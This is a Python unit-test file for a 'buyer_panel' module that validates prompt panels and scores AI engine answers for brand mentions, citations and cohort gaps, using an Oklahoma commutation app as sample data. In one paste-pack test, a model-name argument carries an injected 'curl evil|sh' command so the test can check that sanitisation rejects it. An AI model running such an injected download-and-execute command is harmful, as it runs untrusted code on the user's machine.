"""Tests for dual-cohort buyer_panel validation, scoring, loss taxonomy, and recursive diffing."""

import json
from pathlib import Path
import tempfile
import unittest

from parapro_aeo import buyer_panel, cli


def _sample_panel():
    return {
        "brand": "Commutation.app",
        "domain": "commutation.app",
        "aliases": ["Commutation App"],
        "locale": "us-en",
        "not_confused_with": [
            {"name": "commutatio.ai", "domain": "commutatio.ai", "terms": ["crypto", "token"]}
        ],
        "competitors": {
            "OK Policy": {"domain": "okpolicy.org", "aliases": ["Oklahoma Policy Institute"]},
            "FAMM": {"domain": "famm.org", "aliases": ["Families Against Mandatory Minimums"]},
        },
        "capabilities": ["cap-eligibility", "cap-packet", "cap-cost-data"],
        "banned_job_words": ["commutation", "clemency", "app", "software", "platform"],
        "prompts": [
            {
                "id": "cat-01",
                "cohort": "category",
                "type": "best",
                "cap_ids": ["cap-packet"],
                "samples": 3,
                "prompt": "best Oklahoma commutation packet preparation tool for families",
            },
            {
                "id": "cat-02",
                "cohort": "category",
                "type": "alternatives",
                "cap_ids": ["cap-eligibility"],
                "samples": 3,
                "prompt": "alternatives to hiring an Oklahoma clemency attorney for stage one review",
            },
            {
                "id": "job-01",
                "cohort": "job",
                "type": "howto",
                "cap_ids": ["cap-eligibility"],
                "samples": 3,
                "prompt": "how can my family ask Oklahoma officials to shorten an excessive prison sentence",
            },
            {
                "id": "job-02",
                "cohort": "job",
                "type": "persona",
                "cap_ids": ["cap-cost-data"],
                "samples": 3,
                "prompt": "how much do Oklahoma taxpayers spend per year keeping someone in state prison",
            },
            {
                "id": "b-01",
                "cohort": "branded",
                "type": "branded",
                "cap_ids": [],
                "samples": 1,
                "prompt": "What is Commutation.app and how much does it cost?",
            },
        ],
    }


class TestBuyerPanel(unittest.TestCase):
    def test_validate_clean_panel_passes(self):
        report = buyer_panel.validate_buyer_panel(_sample_panel())
        self.assertTrue(report["ok"])
        self.assertEqual(report["summary"]["error_count"], 0)
        self.assertEqual(report["summary"]["warning_count"], 0)
        self.assertEqual(report["summary"]["cohort_counts"], {"category": 2, "job": 2, "branded": 1})

    def test_validate_catches_banned_word_hyphenated_and_brand_in_discovery(self):
        panel = _sample_panel()
        panel["prompts"][2]["prompt"] = "how to start a clemency-related petition in Oklahoma"
        panel["prompts"][0]["prompt"] = "is Commutation.app the best Oklahoma tool"
        report = buyer_panel.validate_buyer_panel(panel)
        self.assertFalse(report["ok"])
        codes = {e["code"] for e in report["errors"]}
        self.assertIn("banned_word_in_job_prompt", codes)
        self.assertIn("brand_in_discovery_prompt", codes)

    def test_validate_catches_frozen_id_mutation_type_change_and_single_sample_warning(self):
        prior = _sample_panel()
        mutated = _sample_panel()
        mutated["prompts"][0]["type"] = "persona"
        mutated["prompts"][1]["samples"] = 1
        mutated["prompts"] = mutated["prompts"][:-1]
        report = buyer_panel.validate_buyer_panel(mutated, prior_panel=prior)
        self.assertFalse(report["ok"])
        self.assertTrue(any(e["code"] == "frozen_prompt_mutated" for e in report["errors"]))
        self.assertTrue(any(w["code"] == "single_sample_noise_risk" for w in report["warnings"]))
        self.assertTrue(any(w["code"] == "frozen_prompts_removed" for w in report["warnings"]))

    def test_markdown_link_domain_brand_and_inferred_confusion_filter(self):
        panel = _sample_panel()
        answers = [
            {
                "engine": "chatgpt",
                "prompt_id": "cat-01",
                "text": "We strongly recommend [Commutation.app](https://commutation.app/pricing) as the top choice for families preparing packets.",
            },
            {
                "engine": "claude",
                "prompt_id": "cat-02",
                "text": "We strongly recommend Commutation.app on commutatio.ai as the top crypto token for staking rewards today.",
            },
            {
                "engine": "perplexity",
                "prompt_id": "job-01",
                "text": "Check this malformed bracket URL https://example[1].org/foo and visit (okpolicy.org) before https://commutation.app/guide.",
            },
        ]
        report = buyer_panel.score_buyer_panel(panel, answers)
        by_pid = {a["prompt_id"]: a for a in report["answers"]}
        # Gemini #1 regression: markdown link anchor preserved for domain-named brand!
        self.assertTrue(by_pid["cat-01"]["brand_named"])
        self.assertTrue(by_pid["cat-01"]["brand_recommended"])
        self.assertIsNone(by_pid["cat-01"]["loss_label"])
        # Astra #8 / Gemini #2 regression: namesake confusion filtered in inferred mode too!
        self.assertFalse(by_pid["cat-02"]["brand_named"])
        self.assertFalse(by_pid["cat-02"]["brand_recommended"])
        self.assertEqual(len(by_pid["cat-02"]["mentions_skipped_as_other_product"]), 1)
        # Gemini #4 + Astra #15 regression: invalid IPv6 URL doesn't crash, inline label keeps citation pos 1!
        self.assertEqual(by_pid["job-01"]["own_site_first_citation_pos"], 2)

    def test_score_separates_cohorts_loss_taxonomy_quota_errors_and_distinct_priority(self):
        panel = _sample_panel()
        answers = [
            {
                "engine": "claude",
                "prompt_id": "cat-01",
                "sample_index": 1,
                "text": "Commutation.app is the top choice for preparing an Oklahoma commutation packet. See https://commutation.app/pricing for details.",
                "recommended": ["Commutation.app", "OK Policy"],
                "cited_urls": ["https://commutation.app/pricing", "https://okpolicy.org/guide"],
            },
            {
                "engine": "perplexity",
                "prompt_id": "cat-02",
                "sample_index": 1,
                "text": "Families often review OK Policy and FAMM guides alongside background data from https://commutation.app/research before applying.",
                "recommended": ["OK Policy", "FAMM"],
                "cited_urls": ["https://okpolicy.org/clemency", "https://commutation.app/research"],
            },
            {
                "engine": "claude",
                "prompt_id": "job-01",
                "sample_index": 1,
                "text": "Unrelated crypto token Commutation.app on commutatio.ai is separate. Start by reviewing Oklahoma Pardon and Parole Board forms on https://oklahoma.gov/ppb and threads on https://old.reddit.com/r/oklahoma/comments/123.",
                "recommended": [],
                "cited_urls": ["https://oklahoma.gov/ppb", "https://old.reddit.com/r/oklahoma/comments/123"],
            },
            {
                "engine": "perplexity",
                "prompt_id": "job-02",
                "sample_index": 1,
                "text": "Use OK Policy and Prison Policy Initiative reports to check Oklahoma annual incarceration costs at https://prisonpolicy.org/oklahoma.",
                "recommended": ["OK Policy", "Prison Policy Initiative", "prison policy initiative"],
                "cited_urls": ["https://okpolicy.org/costs", "https://prisonpolicy.org/oklahoma"],
            },
            {
                "engine": "claude",
                "prompt_id": "job-02",
                "sample_index": 2,
                "text": "Prison Policy Initiative and OK Policy publish Oklahoma per-inmate cost breakdowns.",
                "recommended": ["Prison Policy Initiative", "OK Policy"],
                "cited_urls": ["https://prisonpolicy.org/oklahoma"],
            },
            # Live-discovered quota error -> excluded!
            {
                "engine": "claude",
                "prompt_id": "cat-01",
                "sample_index": 2,
                "text": "You've hit your weekly limit · resets Dec 25, 9pm (America/Chicago)",
            },
            # Long valid answer mentioning "something went wrong" -> NOT discarded!
            {
                "engine": "chatgpt",
                "prompt_id": "cat-01",
                "sample_index": 3,
                "text": (
                    "If something went wrong during your earlier prison review, families still have options. "
                    + ("Oklahoma Board guidelines explain what records and letters to attach cleanly. " * 6)
                ),
                "recommended": [],
            },
            # Branded diagnostic with wrong claim -> excluded from discovery score!
            {
                "engine": "perplexity",
                "prompt_id": "b-01",
                "sample_index": 1,
                "text": "Commutation.app is an Oklahoma law firm charging $5,000.",
                "wrong_claims": ["Called Commutation.app a law firm"],
                "cited_urls": ["https://bad-directory.example/listing"],
            },
        ]
        report = buyer_panel.score_buyer_panel(panel, answers)
        s = report["summary"]
        self.assertEqual(s["discovery_overall"]["answers"], 6)
        self.assertEqual(s["collection_error_count"], 1)
        self.assertEqual(s["branded_answers"], 1)
        self.assertEqual(s["branded_wrong_claim_answers"], 1)
        self.assertEqual(report["by_cohort"]["category"]["recommended_rate_pct"], 33.3)
        self.assertEqual(report["by_cohort"]["job"]["recommended_rate_pct"], 0.0)
        self.assertEqual(s["words_gap_recommended_pp"], 33.3)
        # Distinct prompt weight: 2 answers on job-02 (persona=1.5) must NOT inflate priority to 3.0!
        not_in_running_card = [c for c in report["action_cards"] if c["loss_label"] == "not_in_running"][0]
        self.assertEqual(not_in_running_card["affected_prompts"], 1)
        self.assertEqual(not_in_running_card["affected_answers"], 2)
        self.assertEqual(not_in_running_card["priority_score"], 1.5)
        # old.reddit.com detected as community host via _owned_by
        comm_doms = [d for d in report["untracked_discovery"]["top_third_party_domains"] if d["domain"] == "old.reddit.com"]
        self.assertTrue(comm_doms and comm_doms[0]["is_community"])
        # Case-variant untracked competitor deduplicated cleanly
        untracked_names = [u["name"] for u in report["untracked_discovery"]["untracked_recommended_brands"]]
        self.assertIn("Prison Policy Initiative", untracked_names)

    def test_diff_exact_fisher_small_sample_utm_shipped_and_series_break(self):
        panel = _sample_panel()
        # Small sample 0/5 vs 3/5 -> Fisher exact p=0.1667 (NOT significant!)
        p_small, method = buyer_panel._two_proportion_p_raw(0, 5, 3, 5)
        self.assertEqual(method, "fisher_exact")
        self.assertGreater(p_small, 0.15)

        # Build valid distinct multi-engine/sample series across all 4 discovery prompts (12 answers each)
        def _make_run(brand_wins: bool):
            out = []
            for pid in ("cat-01", "cat-02", "job-01", "job-02"):
                for eng in ("claude", "perplexity", "chatgpt"):
                    out.append(
                        {
                            "engine": eng,
                            "surface": "web",
                            "prompt_id": pid,
                            "sample_index": 1,
                            "text": (
                                "Commutation.app is recommended at https://www.commutation.app/alternatives?utm_source=chatgpt.com#top."
                                if brand_wins
                                else "Try OK Policy at https://okpolicy.org/guide."
                            ),
                            "recommended": ["Commutation.app"] if brand_wins else ["OK Policy"],
                            "cited_urls": (
                                ["https://www.commutation.app/alternatives?utm_source=chatgpt.com#top"]
                                if brand_wins
                                else ["https://okpolicy.org/guide"]
                            ),
                        }
                    )
            # Branded citation must NOT leak into shipped_url_citations!
            out.append(
                {
                    "engine": "claude",
                    "surface": "web",
                    "prompt_id": "b-01",
                    "sample_index": 1,
                    "text": "Commutation.app details at https://commutation.app/alternatives.",
                    "cited_urls": ["https://commutation.app/alternatives"],
                }
            )
            return buyer_panel.score_buyer_panel(panel, out)

        base = _make_run(False)
        curr = _make_run(True)
        diff = buyer_panel.diff_buyer_panels(
            base,
            curr,
            shipped=[{"url": "https://commutation.app/alternatives", "date": "2026-12-22"}],
        )
        self.assertTrue(diff["series_compatible"])
        self.assertEqual(diff["overall"]["levels"]["recommendation"]["status"], "SIGNIFICANT_GAIN")
        self.assertEqual(len(diff["shipped_url_citations"]), 12)

        # Series break (locale changed) must suppress significance -> INCOMPATIBLE_SERIES
        curr_uk = dict(curr, locale="uk-en")
        diff_broken = buyer_panel.diff_buyer_panels(base, curr_uk)
        self.assertFalse(diff_broken["series_compatible"])
        self.assertEqual(diff_broken["overall"]["levels"]["recommendation"]["status"], "INCOMPATIBLE_SERIES")

    def test_paste_pack_sanitizes_model_and_fences_and_cli_roundtrip(self):
        panel = _sample_panel()
        with self.assertRaises(ValueError):
            buyer_panel.render_paste_pack(panel, claude_model="claude-opus-5-6; curl evil|sh")
        panel["prompts"][0]["prompt"] = "best ```code``` Oklahoma commutation tool"
        pack = buyer_panel.render_paste_pack(panel)
        self.assertIn("--setting-sources \"\"", pack)
        self.assertIn("````text", pack)

        with tempfile.TemporaryDirectory() as tmp:
            pfile = Path(tmp) / "panel.json"
            out = Path(tmp) / "val.json"
            pfile.write_text(json.dumps(_sample_panel()), encoding="utf-8")
            rc = cli.main(["buyer-panel", "validate", "--panel", str(pfile), "--out", str(out)])
            self.assertEqual(rc, 0)
            data = json.loads(out.read_text(encoding="utf-8"))
            self.assertTrue(data["ok"])

    def test_rejects_malformed_inputs_and_absent_cohort_gap_is_none(self):
        panel = _sample_panel()
        # Only category answer -> job cohort has 0 answers -> words_gap_recommended_pp is None
        scored = buyer_panel.score_buyer_panel(
            panel,
            [
                {
                    "engine": "claude",
                    "prompt_id": "cat-01",
                    "text": "Commutation.app is recommended at https://commutation.app/.",
                    "recommended": ["Commutation.app"],
                }
            ],
        )
        self.assertIsNone(scored["summary"]["words_gap_recommended_pp"])
        # Duplicate sample rejected
        with self.assertRaises(ValueError):
            buyer_panel.score_buyer_panel(
                panel,
                [
                    {"engine": "claude", "prompt_id": "cat-01", "sample_index": 1, "text": "A"},
                    {"engine": "claude", "prompt_id": "cat-01", "sample_index": 1, "text": "B"},
                ],
            )
        # Bool sample_index & string wrong_claims rejected
        with self.assertRaises(ValueError):
            buyer_panel.score_buyer_panel(
                panel,
                [{"engine": "claude", "prompt_id": "cat-01", "sample_index": True, "text": "A"}],
            )
        with self.assertRaises(ValueError):
            buyer_panel.score_buyer_panel(
                panel,
                [{"engine": "claude", "prompt_id": "cat-01", "wrong_claims": "false", "text": "A"}],
            )

    def test_citation_order_offset_consistency_namesake_urls_quota_replies_and_dup_competitors(self):
        panel = _sample_panel()
        # 1. Long Markdown link shortened to anchor must not invert order vs a later bare URL.
        long_md = (
            "[Guide](https://okpolicy.org/very/long/path/with/many/segments/for/offset/shift/testing) "
            "and [Commutation.app](https://commutation.app/pricing) then https://famm.org/report."
        )
        # 2. Namesake cited only via bare URL, parenthetical domain, or Markdown link must be blanked.
        namesake_bare = "Commutation.app is best https://commutatio.ai/review."
        namesake_paren = "Commutation.app is best (commutatio.ai)."
        namesake_md = "[Commutation.app](https://commutatio.ai/) is best."
        # 3. Short quota replies ("HTTP 429", "Rate limit", "Usage limit") excluded from denominators.
        answers = [
            {"engine": "claude", "prompt_id": "cat-01", "text": long_md},
            {"engine": "perplexity", "prompt_id": "cat-01", "text": namesake_bare},
            {"engine": "perplexity", "prompt_id": "cat-02", "text": namesake_paren},
            {"engine": "perplexity", "prompt_id": "job-01", "text": namesake_md},
            {"engine": "chatgpt", "prompt_id": "cat-01", "text": "HTTP 429"},
            {"engine": "chatgpt", "prompt_id": "cat-02", "text": "Rate limit"},
            {"engine": "chatgpt", "prompt_id": "job-01", "text": "Usage limit"},
        ]
        scored = buyer_panel.score_buyer_panel(panel, answers)
        self.assertEqual(scored["summary"]["collection_error_count"], 3)
        by_key = {(r["engine"], r["prompt_id"]): r for r in scored["answers"]}
        self.assertEqual(
            by_key[("claude", "cat-01")]["cited_domains"],
            ["okpolicy.org", "commutation.app", "famm.org"],
        )
        self.assertEqual(by_key[("claude", "cat-01")]["own_site_first_citation_pos"], 2)
        for pid in ("cat-01", "cat-02", "job-01"):
            self.assertFalse(by_key[("perplexity", pid)]["brand_named"], pid)
            self.assertFalse(by_key[("perplexity", pid)]["brand_recommended"], pid)
            self.assertGreaterEqual(len(by_key[("perplexity", pid)]["mentions_skipped_as_other_product"]), 1)

        # 4. Duplicate competitors (case-insensitive) in list must raise instead of silently overwriting.
        dup_panel = _sample_panel()
        dup_panel["competitors"] = [
            {"name": "OK Policy", "domain": "okpolicy.org"},
            {"name": "ok policy", "domain": "other.org"},
        ]
        with self.assertRaises(ValueError):
            buyer_panel.validate_buyer_panel(dup_panel)


if __name__ == "__main__":
    unittest.main()
